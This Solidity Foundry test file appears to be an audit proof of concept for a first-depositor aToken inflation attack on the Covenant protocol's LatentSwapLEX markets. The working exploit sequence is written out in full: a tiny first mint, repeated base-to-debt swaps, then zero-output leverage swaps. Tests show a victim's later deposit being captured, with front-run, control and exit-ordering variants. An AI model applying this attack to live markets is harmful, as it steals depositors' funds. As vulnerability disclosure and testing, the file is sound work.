// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity ^0.8.30;

import "forge-std/Test.sol";
import {Covenant, MarketId, MarketParams} from "../../src/Covenant.sol";
import {LatentSwapLEX} from "../../src/lex/latentswap/LatentSwapLEX.sol";
import {FixedPoint} from "../../src/lex/latentswap/libraries/FixedPoint.sol";
import {AssetType, SwapParams, RedeemParams, MintParams, IERC20, TokenPrices} from "../../src/interfaces/ICovenant.sol";
import {ILatentSwapLEX, LexConfig} from "../../src/lex/latentswap/interfaces/ILatentSwapLEX.sol";
import {MockOracle} from "../mocks/MockOracle.sol";
import {MockERC20} from "../mocks/MockERC20.sol";
import {LatentSwapLib} from "../../src/periphery/libraries/LatentSwapLib.sol";

contract VLTH1Test is Test {
    uint160 internal constant P_MAX = uint160((1095445 * FixedPoint.Q96) / 1000000);
    uint160 internal constant P_MIN = uint160(FixedPoint.Q192 / P_MAX);
    uint32 internal constant DURATION = 30 * 24 * 60 * 60;
    uint8 internal constant SWAP_FEE = 0;
    int64 internal constant LN_RATE_BIAS = 5012540000000000;

    Covenant covenant;
    LatentSwapLEX lex;
    MockOracle oracle;
    MockERC20 base;
    MockERC20 quote;
    MarketId mid;
    MarketParams mp;
    IERC20 aT;
    IERC20 zT;
    address attacker = address(0xA77);
    address victim = address(0xB0B);

    uint256 constant INIT = 1_000_000e18;

    function setUp() public { _deploy(false); }

    // scriptParams=false: LEX parameters of the project's own test suite (test/Covenant.t.sol).
    // scriptParams=true: script/CreateLEXParams.json (targetLTV 90%, width 1.1, high 98%, max 99.9%, 2629800s, fee 0).
    function _deploy(bool scriptParams) internal {
        oracle = new MockOracle(address(this));
        base = new MockERC20(address(this), "Base", "BASE", 18);
        quote = new MockERC20(address(this), "Quote", "QTE", 18);
        covenant = new Covenant(address(this));
        if (scriptParams) {
            (uint160 pMin, uint160 pMax) = LatentSwapLib.getMarketEdgePrices(9000, 1100000000000000000);
            uint160 limMax_ = LatentSwapLib.getSqrtPriceFromLTVX96(pMin, pMax, 9990);
            uint160 limH_ = LatentSwapLib.getSqrtPriceFromLTVX96(pMin, pMax, 9800);
            lex = new LatentSwapLEX(address(this), address(covenant), pMax, pMin, limH_, limMax_, LN_RATE_BIAS, 2629800, 0);
        } else {
            uint160 limH = LatentSwapLib.getSqrtPriceFromLTVX96(P_MIN, P_MAX, 9500);
            uint160 limMax = LatentSwapLib.getSqrtPriceFromLTVX96(P_MIN, P_MAX, 9999);
            lex = new LatentSwapLEX(address(this), address(covenant), P_MAX, P_MIN, limH, limMax, LN_RATE_BIAS, DURATION, SWAP_FEE);
        }
        covenant.setEnabledLEX(address(lex), true);
        covenant.setEnabledCurator(address(oracle), true);
        mp = MarketParams({baseToken: address(base), quoteToken: address(quote), curator: address(oracle), lex: address(lex)});
        mid = covenant.createMarket(mp, hex"");
        LexConfig memory cfg = ILatentSwapLEX(address(lex)).getLexConfig(mid);
        aT = IERC20(cfg.aToken);
        zT = IERC20(cfg.zToken);
        base.mint(attacker, INIT);
        base.mint(victim, INIT);
        vm.prank(attacker); base.approve(address(covenant), type(uint256).max);
        vm.prank(victim); base.approve(address(covenant), type(uint256).max);
    }

    function _mint(address who, uint256 amt) internal returns (uint256 a, uint256 z) {
        vm.prank(who);
        (a, z) = covenant.mint(MintParams({marketId: mid, marketParams: mp, baseAmountIn: amt, to: who,
            minATokenAmountOut: 0, minZTokenAmountOut: 0, data: hex"", msgValue: 0}));
    }

    function _swap(address who, AssetType i, AssetType o, uint256 amt) internal returns (uint256) {
        vm.prank(who);
        return covenant.swap(SwapParams({marketId: mid, marketParams: mp, assetIn: i, assetOut: o, to: who,
            amountSpecified: amt, amountLimit: 0, isExactIn: true, data: hex"", msgValue: 0}));
    }

    function _previewSwap(AssetType i, AssetType o, uint256 amt) internal view returns (bool ok, uint256 out) {
        try covenant.previewSwap(SwapParams({marketId: mid, marketParams: mp, assetIn: i, assetOut: o, to: attacker,
            amountSpecified: amt, amountLimit: 0, isExactIn: true, data: hex"", msgValue: 0})) returns (uint256 r, uint128, uint128, TokenPrices memory) {
            return (true, r);
        } catch { return (false, 0); }
    }

    function _redeem(address who, uint256 a, uint256 z) internal returns (uint256) {
        vm.prank(who);
        return covenant.redeem(RedeemParams({marketId: mid, marketParams: mp, aTokenAmountIn: a, zTokenAmountIn: z,
            to: who, minAmountOut: 0, data: hex"", msgValue: 0}));
    }

    function _log(string memory tag) internal {
        console2.log(tag);
        emit log_named_uint("  baseSupply", uint256(covenant.getMarketState(mid).baseSupply));
        emit log_named_uint("  aSupply", aT.totalSupply());
        emit log_named_uint("  zSupply", zT.totalSupply());
    }

    function _maxZeroOut(uint256 hi) internal view returns (uint256 lo) {
        lo = 0;
        while (lo < hi) {
            uint256 m = (lo + hi + 1) / 2;
            (bool ok, uint256 out) = _previewSwap(AssetType.DEBT, AssetType.LEVERAGE, m);
            if (ok && out == 0) lo = m; else hi = m - 1;
        }
    }

    function _firstMintAmount() internal view returns (uint256) {
        for (uint256 amt = 3; amt < 1000; amt++) {
            try covenant.previewMint(MintParams({marketId: mid, marketParams: mp, baseAmountIn: amt, to: attacker,
                minATokenAmountOut: 0, minZTokenAmountOut: 0, data: hex"", msgValue: 0}))
                returns (uint256 a, uint256, uint128, uint128, TokenPrices memory) {
                if (a >= 1) return amt;
            } catch {}
        }
        revert("no first mint amount");
    }

    function _inflate(uint256 targetBase) internal { _inflate(targetBase, 2 hours); }

    function _inflate(uint256 targetBase, uint256 dt) internal {
        // step 1: tiny first mint -> aSupply == 1 wei (smallest amount that yields one aToken wei)
        _mint(attacker, _firstMintAmount());
        _log("after tiny mint");
        uint256 rounds;
        while (covenant.getMarketState(mid).baseSupply < targetBase && rounds < 200) {
            rounds++;
            uint256 bs = covenant.getMarketState(mid).baseSupply;
            // add base, receive only zTokens (aSupply unchanged)
            _swap(attacker, AssetType.BASE, AssetType.DEBT, bs < (1 << 60) ? bs : bs / 2);
            // burn zTokens into aToken equity for zero aToken output
            for (uint256 k; k < 8; k++) {
                uint256 zb = zT.balanceOf(attacker);
                uint256 amt = _maxZeroOut(zb);
                if (amt == 0) break;
                _swap(attacker, AssetType.DEBT, AssetType.LEVERAGE, amt);
            }
            if (dt > 0) vm.warp(block.timestamp + dt);
        }
        emit log_named_uint("rounds", rounds);
        // bring the dex price back towards target so later mints get normal zTokens
        _swap(attacker, AssetType.BASE, AssetType.DEBT, covenant.getMarketState(mid).baseSupply / 2);
        if (dt > 0) vm.warp(block.timestamp + dt);
    }

    function test_VLT_H1_aTokenInflationStealsMinterEquity() public {
        _inflate(50e18);
        _log("after inflation");
        uint256 attackerA = aT.balanceOf(attacker);
        assertEq(attackerA, aT.totalSupply());

        uint256 victimDeposit = 20e18;
        uint256 vBefore = base.balanceOf(victim);
        (uint256 va, uint256 vz) = _mint(victim, victimDeposit);
        emit log_named_uint("victim aTokens", va);
        emit log_named_uint("victim zTokens", vz);
        _log("after victim mint");
        assertEq(va, 0, "victim got aTokens");

        // victim exits with everything it has (its zTokens)
        vm.warp(block.timestamp + 2 hours);
        uint256 vOut = _redeem(victim, 0, vz);
        emit log_named_uint("victim redeemed base", vOut);
        emit log_named_uint("victim loss", vBefore - base.balanceOf(victim));

        // attacker exits fully
        uint256 aBefore = base.balanceOf(attacker);
        vm.warp(block.timestamp + 2 hours);
        uint256 aOut = _redeem(attacker, aT.balanceOf(attacker), zT.balanceOf(attacker));
        emit log_named_uint("attacker redeemed", aOut);
        uint256 vLoss = INIT - base.balanceOf(victim);
        uint256 aProfit = base.balanceOf(attacker) - INIT;
        emit log_named_uint("attacker net profit", aProfit);
        assertEq(aT.balanceOf(attacker) + zT.balanceOf(attacker), 0, "attacker fully exited");
        assertGt(vLoss, 10e18, "victim lost > half its deposit");
        assertApproxEqAbs(aProfit, vLoss, 10, "attacker profit == victim loss");
        aOut; vOut;
    }

    // Same-block variant (front-run of a market's first real deposit): no time passes.
    function test_VLT_H1_sameBlockFrontRun() public {
        _inflate(3e17, 0);
        _log("after same-block inflation");
        uint256 vBefore = base.balanceOf(victim);
        (uint256 va, uint256 vz) = _mint(victim, 3e17);
        emit log_named_uint("victim aTokens", va);
        emit log_named_uint("victim zTokens", vz);
        assertEq(va, 0);
        uint256 vOut = _redeem(victim, 0, vz);
        emit log_named_uint("victim loss", vBefore - base.balanceOf(victim));
        uint256 aOut = _redeem(attacker, aT.balanceOf(attacker), zT.balanceOf(attacker));
        emit log_named_uint("attacker net profit", base.balanceOf(attacker) - INIT);
        assertGt(base.balanceOf(attacker), INIT + 0.15e18);
        assertApproxEqAbs(base.balanceOf(attacker) - INIT, vBefore - base.balanceOf(victim), 10);
        vOut; aOut;
    }
    // ---------------------------------------------------------------- exit helpers
    function _tryRedeem(address who, uint256 a, uint256 z) internal returns (bool ok, bytes4 sel) {
        vm.prank(who);
        try covenant.redeem(RedeemParams({marketId: mid, marketParams: mp, aTokenAmountIn: a, zTokenAmountIn: z,
            to: who, minAmountOut: 0, data: hex"", msgValue: 0})) returns (uint256) {
            return (true, bytes4(0));
        } catch (bytes memory err) {
            if (err.length >= 4) sel = bytes4(err);
            return (false, sel);
        }
    }

    function _tryRedeemPreview(address who, uint256 a, uint256 z) internal view returns (bool, bytes4 sel) {
        try covenant.previewRedeem(RedeemParams({marketId: mid, marketParams: mp, aTokenAmountIn: a, zTokenAmountIn: z,
            to: who, minAmountOut: 0, data: hex"", msgValue: 0})) returns (uint256, uint128, uint128, TokenPrices memory) {
            return (true, bytes4(0));
        } catch (bytes memory err) {
            if (err.length >= 4) sel = bytes4(err);
            return (false, sel);
        }
    }

    // Fully exits `who` while respecting redeem caps: try everything at once, otherwise redeem the largest
    // proportional slice (a and z together, aToken slice may round to 0) the cap allows; wait 1h per attempt.
    function _exitAll(address who) internal returns (uint256 hoursWaited, uint256 capReverts) {
        for (uint256 it; it < 400; it++) {
            uint256 a = aT.balanceOf(who);
            uint256 z = zT.balanceOf(who);
            if (a == 0 && z == 0) return (hoursWaited, capReverts);
            (bool ok,) = _tryRedeem(who, a, z);
            if (!ok) {
                capReverts++;
                for (uint256 d = 2; d <= 1 << 20; d <<= 1) {
                    if (a / d == 0 && z / d == 0) break;
                    (ok,) = _tryRedeem(who, a / d, z / d);
                    if (ok) break;
                }
            }
            vm.warp(block.timestamp + 1 hours);
            hoursWaited++;
        }
        revert("could not exit within 400h");
    }

    // ------------------------------------------------------------ control case
    // Same opening (attacker makes the 3-wei first mint) but no inflation: the 20e18 depositor gets aTokens,
    // recovers ~all of its deposit, and the early minter gains nothing.
    function test_VLT_H1_control_noInflation() public {
        _mint(attacker, 3);
        vm.warp(block.timestamp + 2 hours);
        (uint256 va, uint256 vz) = _mint(victim, 20e18);
        emit log_named_uint("control victim aTokens", va);
        emit log_named_uint("control victim zTokens", vz);
        assertGt(va, 0, "victim should receive aTokens");
        vm.warp(block.timestamp + 2 hours);
        (uint256 h,) = _exitAll(victim);
        emit log_named_uint("control victim exit hours", h);
        emit log_named_int("control victim pnl", int256(base.balanceOf(victim)) - int256(INIT));
        assertApproxEqRel(base.balanceOf(victim), INIT, 0.001e18, "victim should not lose >0.1% without the attack");
        _exitAll(attacker);
        assertLe(base.balanceOf(attacker), INIT + 1e9, "attacker should not profit without the attack");
    }

    // ------------------------------------------------ attacker exits FIRST
    // The victim keeps its zTokens in the market. Can the attacker still extract the stolen equity given
    // redeem caps and that its whole aToken position is one indivisible wei?
    function test_VLT_H1_attackerExitsFirst_victimStays() public {
        uint256 t0 = block.timestamp;
        _inflate(50e18);
        emit log_named_uint("inflation phase hours", (block.timestamp - t0) / 1 hours);
        (uint256 va,) = _mint(victim, 20e18);
        assertEq(va, 0, "victim got aTokens");
        vm.warp(block.timestamp + 1 hours);
        (bool ok1, bytes4 sel1) = _tryRedeemPreview(attacker, aT.balanceOf(attacker), zT.balanceOf(attacker));
        emit log_named_uint("attacker one-shot exit possible (1=yes)", ok1 ? 1 : 0);
        emit log_named_bytes32("one-shot revert selector", bytes32(sel1));
        // Phase A: attacker pulls out everything it can while the victim stays (zTokens in capped slices).
        (bool done, uint256 h, uint256 capReverts) = _exitUntilStuck(attacker);
        emit log_named_uint("phase A attacker fully exited (1=yes)", done ? 1 : 0);
        emit log_named_uint("phase A hours", h);
        emit log_named_uint("phase A capped attempts", capReverts);
        emit log_named_uint("phase A attacker aTokens left", aT.balanceOf(attacker));
        emit log_named_uint("phase A attacker zTokens left", zT.balanceOf(attacker));
        emit log_named_int("phase A attacker realised pnl (equity still locked)", int256(base.balanceOf(attacker)) - int256(INIT));
        _probeAtokenExits();
        // Phase B: victim exits (capped slices); afterwards the attacker's remaining redeem is a full redeem.
        (uint256 hv,) = _exitAll(victim);
        int256 vpnl = int256(base.balanceOf(victim)) - int256(INIT);
        emit log_named_int("victim pnl", vpnl);
        emit log_named_uint("victim exit hours", hv);
        _exitAll(attacker);
        int256 profit = int256(base.balanceOf(attacker)) - int256(INIT);
        emit log_named_int("attacker net profit after full exit", profit);
        emit log_named_uint("base left in market", uint256(covenant.getMarketState(mid).baseSupply));
        assertEq(aT.balanceOf(attacker) + zT.balanceOf(attacker), 0, "attacker fully exited");
        assertGt(profit, 5e18, "attacker profit after full exit");
        assertLt(vpnl, -5e18, "victim loss");
        assertApproxEqAbs(uint256(profit), uint256(-vpnl), 10, "profit == loss");
    }

    // Every exit path for the attacker's single aToken wei while the victim's zTokens are still in the market.
    function _probeAtokenExits() internal {
        if (aT.balanceOf(attacker) == 0) return;
        uint256 z = zT.balanceOf(attacker);
        (, bytes4 sel) = _tryRedeemPreview(attacker, 1, 0);
        emit log_named_bytes32("redeem(1 aToken) selector (0=ok)", bytes32(sel));
        (, sel) = _tryRedeemPreview(attacker, 1, z);
        emit log_named_bytes32("redeem(1 aToken, all z) selector (0=ok)", bytes32(sel));
        (bool ok2,) = _previewSwap(AssetType.LEVERAGE, AssetType.DEBT, 1);
        emit log_named_uint("swap LVRG->DEBT ok", ok2 ? 1 : 0);
        (ok2,) = _previewSwap(AssetType.LEVERAGE, AssetType.BASE, 1);
        emit log_named_uint("swap LVRG->BASE ok", ok2 ? 1 : 0);
    }

    // like _exitAll but returns when no progress is possible for 6 consecutive hours
    function _exitUntilStuck(address who) internal returns (bool done, uint256 hoursWaited, uint256 capReverts) {
        uint256 stale;
        for (uint256 it; it < 400; it++) {
            uint256 a = aT.balanceOf(who);
            uint256 z = zT.balanceOf(who);
            if (a == 0 && z == 0) return (true, hoursWaited, capReverts);
            (bool ok,) = _tryRedeem(who, a, z);
            if (!ok) {
                capReverts++;
                for (uint256 d = 2; d <= 1 << 20; d <<= 1) {
                    if (a / d == 0 && z / d == 0) break;
                    (ok,) = _tryRedeem(who, a / d, z / d);
                    if (ok) break;
                }
            }
            stale = ok ? 0 : stale + 1;
            if (stale >= 6) return (false, hoursWaited, capReverts);
            vm.warp(block.timestamp + 1 hours);
            hoursWaited++;
        }
    }

    // --------------------------------- deployment-script LEX parameters
    function test_VLT_H1_deployScriptParams() public {
        _deploy(true);
        _inflate(50e18);
        (uint256 va,) = _mint(victim, 20e18);
        emit log_named_uint("script-params victim aTokens", va);
        assertEq(va, 0, "victim got aTokens");
        vm.warp(block.timestamp + 1 hours);
        _exitUntilStuck(attacker);
        _exitAll(victim);
        _exitAll(attacker);
        assertEq(aT.balanceOf(attacker) + zT.balanceOf(attacker), 0, "attacker fully exited");
        int256 profit = int256(base.balanceOf(attacker)) - int256(INIT);
        int256 vpnl = int256(base.balanceOf(victim)) - int256(INIT);
        emit log_named_int("script-params attacker net profit", profit);
        emit log_named_int("script-params victim pnl", vpnl);
        assertGt(profit, 5e18);
        assertLt(vpnl, -5e18);
        assertApproxEqAbs(uint256(profit), uint256(-vpnl), 10);
    }
}
